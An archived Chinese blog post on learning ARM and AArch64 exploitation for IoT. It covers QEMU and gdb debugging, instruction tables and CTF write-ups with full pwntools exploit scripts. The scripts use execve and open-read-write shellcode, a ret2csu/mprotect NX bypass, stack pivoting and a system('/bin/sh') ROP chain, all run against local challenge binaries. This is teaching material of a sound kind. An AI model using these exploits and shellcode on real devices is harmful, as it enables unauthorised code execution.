---
title: arm基础
author: zer00ne
blog_name: Hexo
blog_url: https://khighl.github.io/
source_url: https://khighl.github.io/2025/05/29/arm%E5%9F%BA%E7%A1%80
published_at: '2025-05-28'
archived_at: '2027-01-02'
category: 03-binary-reverse
tags: []
summary: 从0开始的iot学习记录-arm篇前言 这篇博客会持续更新,作为我入坑iot的异架构学习记录 会记录刷题记录和arm汇编指令集 感谢winmt师傅,孤鸿师傅和爱师傅的帮助指导和🍐 环境配置和启动,调试配置环境主要需要的是gdbserver,gdb-multiarch和qemu可以参考孤鸿师傅的博客配置:Blog
  启动,...
license: 版权归原作者所有
content_hash: sha256:818505a390eb6d7c11a5663981fb0a40dc84ced6093513d3bb0d0392bb1f541c
---

> **原文标题**：arm基础
> **作者 / 博客**：zer00ne（[Hexo](https://khighl.github.io/)）
> **原文链接**：<https://khighl.github.io/2025/05/29/arm%E5%9F%BA%E7%A1%80>
> **发布日期**：2025-05-28 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 从0开始的iot学习记录-arm篇

## 前言

- 这篇博客会持续更新,作为我入坑iot的异架构学习记录
- 会记录刷题记录和arm汇编指令集
- 感谢winmt师傅,孤鸿师傅和爱师傅的帮助指导和🍐

## 环境配置和启动,调试

### 配置环境

主要需要的是gdbserver,gdb-multiarch和qemu
可以参考孤鸿师傅的博客配置:[Blog](https://zikh26.github.io/)

### 启动,调试

启动直接使用

```shell
qemu-aarch64 ./pwn
```

调试分为直接调试和加载进程调试

#### 直接调试

在shell中输入

```shell
qemu-aarch64 -g 1234 ./pwn
```

qemu设置架构,-g指定端口为1234,运行的文件为./pwn

此时在另一个端口输入

```shell
gdb-multiarch ./pwn
```

此时进入gdb

![1748512358538](./images/01.webp)

在 gdb中输入

```
target remote localhost:2234
```

连接2234端口,此时就可以正常使用gdb了

![1748512444938](./images/02.webp)

#### 加载进程调试

我们如果想看exp的效果,可以使用这个调试模式

在exp创建进程对象时使用

```python
io = process(["qemu-aarch64", "-g", "4234","./pwn"])
```

然后运行exp时exp会被卡住,等待远程连接,此时重复直接调试的步骤

![1748512711933](./images/03.webp)

exp进程被卡住

![1748512736753](./images/04.webp)

远程连接

## 汇编指令集介绍

这段会持续更新,直到把所有指令搞得差不多懂了(精简指令集这个应该不难吧)

arm属于精简指令集,每条指令都是8/4字节对齐

### AARCH64

#### 运算

指令
含义
示例
说明

`MOV`
移动数据
`MOV X0, X1`
把`X1`的值赋给`X0`,`X1`还可以是`16`位`立即数`

`ADD`
加法
`ADD X0, X1, X2`
`X0 = X1 + X2`

`SUB`
减法
`SUB X0, X1, X2`
`X0 = X1 - X2`

`MUL`
乘法
`MUL X0, X1, X2`
`X0 = X1 * X2`

`AND`
按位与
`AND X0, X1, X2`
位运算

`ORR`
按位或
`ORR X0, X1, X2`
位运算

`EOR`
异或
`EOR X0, X1, X2`
位运算

`LSL`
左移
`LSL X0, X1, #3`
`X0 = X1

`LSR`
右移
`LSR X0, X1, #2`
`X0 = X1 >> 2`

`CMP`
比较
`CMP X0, X1`
实际是`SUB`，不存结果，仅影响标志位

#### 数据加载与存储

指令
含义
示例
说明

`LDR`
加载
`LDR X0, [X1]`
从`X1`指向的地址读取值存入`X0`

`STR`
存储
`STR X0, [X1]`
把`X0`的值写入`X1`指向的地址

`LDP`
成对加载
`LDP X0, X1, [SP]`
加载两个值

`STP`
成对存储
`STP X0, X1, [SP, #-16]!`
一次存两个，常用于保存栈帧

#### 跳转

指令
含义
示例
说明

`B`
无条件跳转
`B label`
跳转到 label

`BL`
跳转并链接
`BL func`
调用函数（保存返回地址到`X30`）

`BR`
跳转寄存器
`BR X30`
类似`RET`

`RET`
返回,跳转到`X30`
`RET`
相当于`BR X30`

#### 条件跳转

配合CMP使用

指令
含义
条件
示例

`B.EQ`/`BEQ`
相等
Z=1
`BEQ label`

`B.NE`/`BNE`
不相等
Z=0
`BNE label`

`B.LT`/`BLT`
小于
N≠V
`BLT label`

`B.LE`/`BLE`
小于等于
Z=1 or N≠V
`BLE label`

`B.GT`/`BGT`
大于
Z=0 and N=V
`BGT label`

`B.GE`/`BGE`
大于等于
N=V
`BGE label`

#### 系统调用

指令
含义
示例

`NOP`
空操作
`NOP`

`BRK`
触发断点
`BRK #0`

`SVC`
触发系统调用
`SVC #0`

## `HINT` 优化提示（用于处理器）

adr可以将label标签的地址加载到寄存器中,比如adr x0,binsh

此时在汇编处的ascii前加上binsh标签,就可以直接将/bin/sh的地址赋值给x0

这样可以完成在shellcode内部的字符串地址转化

其中LDP的扩展使用

- LDP X19, X20, [SP,#0x10]从SP+0x10开始弹出两个8字节数据给X19和X20
- LDP X29, X30, [SP+var_s0],#0x40从SP+var_s0弹出数据后,将SP自增0x40

STP的扩展使用

- STP X29, X30, [SP,#var_s0]!将X29和X30存放在SP+var_s0后将SP+var_s0回写给SP(!的作用)相当于先进行偏移,后进行存储操作
- STP X29, X30, [SP, #-0x50]则只是将X29和X30存放在SP+var_s0,不会改变SP

### ARM

#### 运算

指令
含义
示例
说明

`MOV`
数据传送
`mov r0, #1`
将立即数1放入r0

`MVN`
取反
`mvn r0, #0`
r0 =~0

`ADD`
加法
`add r1, r0, #2`
r1 = r0 + 2

`SUB`
减法
`sub r2, r1, r0`
r2 = r1 - r0

`RSB`
反向减法
`rsb r3, r0, #5`
r3 = 5 - r0

`AND`
按位与
`and r4, r0, r1`
r4 = r0 & r1

`ORR`
按位或
`orr r5, r0, r1`
r5 = r0

`EOR`
异或
`eor r6, r0, r1`
r6 = r0 ^ r1

`CMP`
比较
`cmp r0, #1`
设置标志位

`TST`
测试
`tst r0, r1`
按位与，不改变寄存器，只设置标志位

#### 数据加载与储存

指令
含义
示例
说明

`LDR`
加载字
`ldr r0, [r1]`
从内存中加载值到 r0

`STR`
存储字
`str r0, [r1]`
将 r0 存入内存

`LDRB`
加载字节
`ldrb r0, [r1]`
只加载 1 字节

`STRB`
存储字节
`strb r0, [r1]`
存入 1 字节

`LDMFD`
加载多寄存器
`ldmfd sp!, {r0-r3}`
从栈中加载多个寄存器

`STMFD`
存储多寄存器
`stmfd sp!, {r0-r3}`
将多个寄存器入栈

#### 指令流控制

指令
含义
示例
说明

`B`
跳转
`b loop`
跳转到 loop

`BL`
跳转并保存
`bl func`
调用函数，返回地址存在 LR

`BX`
跳转寄存器
`bx lr`
跳转到 LR

`BLX`
跳转切换模式
`blx r3`
跳转并切换 Thumb/ARM 模式

#### 栈操作

指令
含义
示例
说明

`PUSH`
入栈
`push {r4, r5, lr}`
保存寄存器

`POP`
出栈
`pop {r4, r5, pc}`
恢复寄存器，跳转

`STMFD`
存储多寄存器（Full Descending）
`stmfd sp!, {r0-r3}`
等价于 push

`LDMFD`
加载多寄存器
`ldmfd sp!, {r0-r3}`
等价于 pop

#### 其他

指令
说明

`ADR`
计算**当前 PC 相对地址**，将其写入一个寄存器

`ADRP`
类似`ADR`，但对齐到**4KB页（Page）边界**，只获取页地址部分，常用于构建绝对地址

## 题目练习

### baby_arm

#### 简要分析

![1748514329534](./images/05.webp)

只开启了NX保护

![1748514280009](./images/06.webp)

![1748514296520](./images/07.webp)

允许我们先向bss上写入0x200个字节,然后调用了一个可以溢出的函数

而且可以看到elf中包含mprotect和init函数,那我们就可以使用mprotect对抗NX保护,然后执行写在bss上的shellcode

#### shellcode书写

如果想使用pwntools库的shellcode,直接使用

```python
context(os = 'linux', arch = 'aarch64')
shellcode=asm(shellcraft.sh())
```

当然了,手搓shellcode是每个pwn手必备的技能,通过手写汇编会加强我们对指令集的熟悉和理解

贴一张aarch64常用系统调用表

编号
系统调用名称
描述

64
write
写入文件

63
read
读取文件

56
openat
打开文件

57
close
关闭文件

93
exit
退出进程

94
exit_group
退出线程组

80
fstat
获取文件状态信息

221
execve
执行程序

##### 调用execve

```python
sc = asm("
    add x0, x30, #20
    mov x1, xzr
    mov x2, xzr
    mov x8, #221
    svc 0
    .ascii "/bin/sh\\0"
")
```

我们是通过x30跳转到shellcode上的,所有可以通过0x30+offset寻址/bin/sh

xzr寄存器是arm架构下一个值恒为0的寄存器,我们用这个清空寄存器

x8用于设置系统调用号,其中execve的系统调用号是221

svc用于触发系统调用

此时会执行execve(“/bin/sh”,0,0)

##### orw调用

在aarch64中,open已经被废弃,只剩下了openat

如果想打开名为flag的文件,应该调用openat(-100,”./flag”,0,0)

```python
sc = asm("""
        mov x0,-100
        add x1,x30,#0x1f0
        mov x2,xzr
        mov x3,xzr
        mov x8,#56
        svc 0
        add x1,sp,#256
        mov x2,#50
        mov x8,#63
        svc 0
        mov x0,#1
        mov x8,#64
        svc 0
        """)
```

#### 对抗NX保护

我们想要调用mprotect,参数设置还是很简单的,和x86中的ret2csu几乎相同

但是ret2csu中的调用部分:此时的got表中还没有mprotect的真实函数地址😵感谢winmt师傅教学

- 我们可以先将mprotect的plt表写在bss上
- 然后ret2csu中的call的[地址]写为bss的地址,这样就可以正常调用mportect

调用后直接跳转到shellcode就成了

#### EXP

```python
from pwn import *
context(os = 'linux', arch = 'aarch64')
#io = process(["qemu-aarch64", "-g", "4234","./pwn"])
#io = process(["qemu-aarch64", "-L", "./", "-g", "3234", "./pwn"])
io = process("qemu-aarch64 -L ./ ./pwn", shell = True)
#gdb.attach(io,"b *0x4007F0")
io.recvuntil(b"Name:")
'''
sc = asm("
    add x0, x30, #20
    mov x1, xzr
    mov x2, xzr
    mov x8, #221
    svc 0
    .ascii "/bin/sh\\0"
")
'''
#sc = asm(shellcraft.sh())
#sc=asm(shellcraft.cat("./flag"))
#print(disasm(sc))
sc = asm("""
        mov x0,-100
        add x1,x30,#0x1f0
        mov x2,xzr
        mov x3,xzr
        mov x8,#56
        svc 0
        add x1,sp,#0x100
        mov x2,#0x100
        mov x8,#63
        svc 0
        mov x0,#1
        mov x8,#64
        svc 0
        """)
io.send(p64(0x400600)+sc.ljust(0x1f0,b'\x00')+b"./flag\x00\x00")
csu1=0x4008CC
csu2=0x4008AC
payload =b'a'*0x48+p64(csu1)+p64(0)+p64(csu2)
payload+=p64(0)+p64(1)
payload+=p64(0x411068)+p64(7)
payload+=p64(0x10000)+p64(0x411000)
payload+=p64(0)+p64(0x411070)
io.send(payload)
io.interactive()
```

### stack_buffer_overflow_basic

![1748835253207](./images/08.webp)

![1748835283934](./images/09.webp)

栈有可执行权限,且程序会打印出栈地址,我们可以在栈上写shellcode,然后跳转到shellcode上

#### arm架构的shellcode书写

##### execve

仍然是执行execve(“/bin/sh”,0,0)

其中arm结构的参数通过寄存器+栈传递

寄存器
用途说明

`r0`~`r3`
前四个参数使用这四个寄存器传递（依次排布）

`r4`~`r10`
用于保存局部变量或 callee-saved 寄存器（函数内部可用，但调用者期望其不变）

`r11`
栈底寄存器,临时变量的地址由r11+offset寻址

`r13`
栈指针（SP）

`r14`
链接寄存器（LR）

`r15`
程序计数器（PC）

超过 4 个参数
从第 5 个参数开始，压入栈中由 SP 引用

首先我们要把r0-r3清空,然后把r0填入/bin/sh的地址

然后向r7填入execve的系统调用号#11,执行svc #0

```python
shellcode=asm("""
        eor r0,r0,r0
        eor r1,r1,r1
        eor r2,r2,r2
        adr r0, binsh
        mov r7,#0xb
        svc #0
binsh:
        .ascii "/bin/sh\\0"
        """)
```

##### orw

常用系统调用号表

编号
系统调用名
参数说明

## 0 `restart_syscall`

1
`exit`
`int error_code`

## 2 `fork`

3
`read`
`unsigned int fd`,`char *buf`,`size_t count`

4
`write`
`unsigned int fd`,`const char *buf`,`size_t count`

5
`open`
`const char *filename`,`int flags`,`umode_t mode`

6
`close`
`unsigned int fd`

7
`waitpid`
`pid_t pid`,`int *status`,`int options`

8
`creat`
`const char *pathname`,`umode_t mode`

9
`link`
`const char *oldname`,`const char *newname`

10
`unlink`
`const char *pathname`

11
`execve`
…

shellcode

```python
shellcode=asm('''
open:
        adr r0,flag
        eor r1,r1,r1
        eor r2,r2,r2
        mov r7,#5
        svc #0
read:
        adr r1,buf
        mov r2,#0x50
        mov r7,#3
        svc #0
write:
        mov r0,#1
        mov r7,#4
        svc #0
flag:
        .ascii "./flag\\0"
buf:
        .ascii "yes!"
        ''')
```

#### EXP

```python
from pwn import *
#context.log_level='debug'
#io=process(["qemu-arm","-g","2234","./pwn"])
io = process("qemu-arm -L ./ ./pwn", shell = True)
context.arch='arm'
io.recvuntil(b"Give me data to dump:\n")
io.sendline(b'a'*4)
shellcode_addr=int(io.recv(10),16)
print(hex(shellcode_addr))
io.sendlineafter(b"Dump again (y/n):\n",b"y")
io.recvuntil(b"Give me data to dump:\n")

shellcode=asm("""
        eor r0,r0,r0
        eor r1,r1,r1
        eor r2,r2,r2
        adr r0, binsh
        mov r7,#0xb
        svc #0
binsh:
        .ascii "/bin/sh\\0"
        """)
'''
shellcode=asm("""
open:
        adr r0,flag
        eor r1,r1,r1
        eor r2,r2,r2
        mov r7,#5
        svc #0
read:
        adr r1,buf
        mov r2,#0x50
        mov r7,#3
        svc #0
write:
        mov r0,#1
        mov r7,#4
        svc #0
flag:
        .ascii "./flag\\0"
buf:
        .ascii "yes!"
        """)
'''
payload=shellcode.ljust(0xa0,b'\x00')+p32(0)+p32(shellcode_addr)
io.sendline(payload)
io.sendlineafter(b"Dump again (y/n):\n",b"n")
io.interactive()
```

### stack_spraying

![1748841128968](./images/10.webp)

![1748841140353](./images/11.webp)

拥有一个明显的栈溢出,还有system函数,可以rce

因为elf中没有现成的rce指令,我们需要将栈迁移到bss上,然后注入命令后再次溢出到system附近

![1748841357209](./images/12.webp)

system的参数是由r11+offset确定的,而我们已知bss的地址

所以

#### EXP

```python
from pwn import *
#io = process("qemu-arm -L ./ ./pwn", shell = True)
io=process('./pwn')
#io=process(["qemu-arm","-g","2211","./pwn"])
elf=ELF('./pwn')
bss=elf.bss()+0x400-8
payload=b'\x00'*0x40+p32(bss+0x44)+p32(0x10658)
io.sendline(payload)
print(hex(bss))
pop=0x0001055c#{r0, r1, r4, r8, fp, ip, sp, pc}
payload=p32(bss+0x18)+p32(0x105A0)+p32(bss+0x10)+p32(0)+b"cat flag\x00"
payload=payload.ljust(0x40,b'a')+p32(bss+4)+p32(0x10680)
print(payload)
io.sendline(payload)
io.interactive()
```

要点

- scanf会对\x0c进行截断,\x0c 被当成控制字符 Form Feed，类似于换页符、换行符，会被终端解释为“输入结束”
- arm中调用system时要保持SP指针8字节对齐
- 所以我们要在栈迁移时注意地址的对齐和不能出现\x0c

### typo

![1748843948694](./images/13.webp)

符号表被剔除干净了,什么都找不到

即使使用gdb也很难找到程序的逻辑

![1748844006845](./images/14.webp)

#### 判断溢出长度

根据程序的运行可以看到我们能输入一些内容,猜测是栈溢出

溢出长度我们可以手动写个脚本简单fuzz一下

```python
from pwn  import *
#io=process('./pwn')
i=1
def pwn():
    global i
    io.sendlineafter(b"Input ~ if you want to quit\n",b"")
    io.recvuntil(b"------Begin------\n")
    io.recvline()
    io.send(b'a'*i)
while True:
    io=process('./pwn')
    pwn()
    try:
        n=io.recv(timeout=2)
        if b"E.r.r.o.r." in n:
            i+=1
            print(f"{hex(i)} is not the true lenth")
            io.close()
    except EOFError:
        print(f"{hex(i)} is the true lenth!!!!!!!!!!!!")
        break
        io.close()
io.interactive()
```

当达到溢出长度时程序会崩溃,经过测试得到len=0x70

![1748844231015](./images/15.webp)

由于程序的静态编译的,我们可以在elf中找到足够的gadget调用system(“/bin/sh”)

![1748844384129](./images/16.webp)

所以简单的栈溢出

#### EXP

```python
from pwn import *
io=process('./pwn')
rdi=0x20904
binsh=0x6c384
system=0x110B4
payload=b'a'*0x70+p32(rdi)+p32(binsh)*2+p32(system)
io.sendline()
io.send(payload)
io.interactive()
```
